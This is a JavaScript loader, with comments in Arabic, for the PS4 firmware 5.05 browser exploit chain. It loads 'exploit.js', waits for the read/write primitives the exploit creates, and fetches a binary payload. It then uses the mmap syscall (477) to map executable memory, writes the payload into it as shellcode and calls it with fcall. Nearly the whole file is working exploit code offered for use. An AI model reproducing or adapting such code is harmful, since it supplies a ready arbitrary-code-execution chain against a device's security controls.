/* 5.05 — shellcode يُكتب ثم fcall
   ES5 خالص: لا arrow ولا let/const — متصفح PS4 قديم. */
(function (w) {
  function loadSeq(list, done) {
    var i = 0;
    function next() {
      if (i >= list.length) { done(); return; }
      var s = document.createElement("script");
      s.src = list[i++];
      s.onload = next;
      s.onerror = function () { done(); };
      document.head.appendChild(s);
    }
    next();
  }

  /* ينتظر ظهور المتغيّرات التي تُنشئها السلسلة. يمرّر ok=true/false حتى
     يعرف المستدعي إن كانت السلسلة جاهزة فعلاً أم انتهت المهلة. */
  function waitFor(names, done, limit) {
    var t = 0, max = limit || 100, n = setInterval(function () {
      var ok = true;
      for (var i = 0; i < names.length; i++) {
        if (typeof w[names[i]] === "undefined") { ok = false; }
      }
      if (ok) { clearInterval(n); done(true); return; }
      if (++t > max) { clearInterval(n); done(false); }
    }, 300);
  }

  function send(file, done) {
    var req = new XMLHttpRequest();
    req.responseType = "arraybuffer";
    req.open("GET", file);
    req.onreadystatechange = function () {
      if (req.readyState !== 4) { return; }
      if (req.status && req.status !== 200) { done(false); return; }
      try {
        var pad = 4 - (req.response.byteLength % 4) % 4;
        var tmp = new Uint8Array(req.response.byteLength + pad);
        tmp.set(new Uint8Array(req.response), 0);
        var sc = new Uint32Array(tmp.buffer);
        var addr = new w.int64(0x26100000, 0x00000009);
        w.p.syscall(477, addr, 0x300000, 7, 0x41000, -1, 0);
        for (var i = 0; i < sc.length; i++) { w.p.write4(addr.add32(0x100000 + i * 4), sc[i]); }
        w.p.fcall(addr);
        done(true);
      } catch (e) { done(false); }
    };
    req.send();
  }

  w.MK_INIT = function (done) {
    loadSeq(["exploit.js"], function () { waitFor(["p", "int64"], done); });
  };

  w.MK_SEND = function (file, label, done) {
    /* إن لم تكن السلسلة أنهت عملها بعد ننتظرها (حتى 9 ثوانٍ) بدل إعلان
       «تعذّرت السلسلة» فوراً — الضغط المبكر كان يسبب هذا الخطأ. */
    if (!w.p || !w.int64) {
      waitFor(["p", "int64"], function (ok) {
        if (ok) { send(file, done); } else { done(false); }
      }, 30);
      return;
    }
    send(file, done);
  };
})(window);
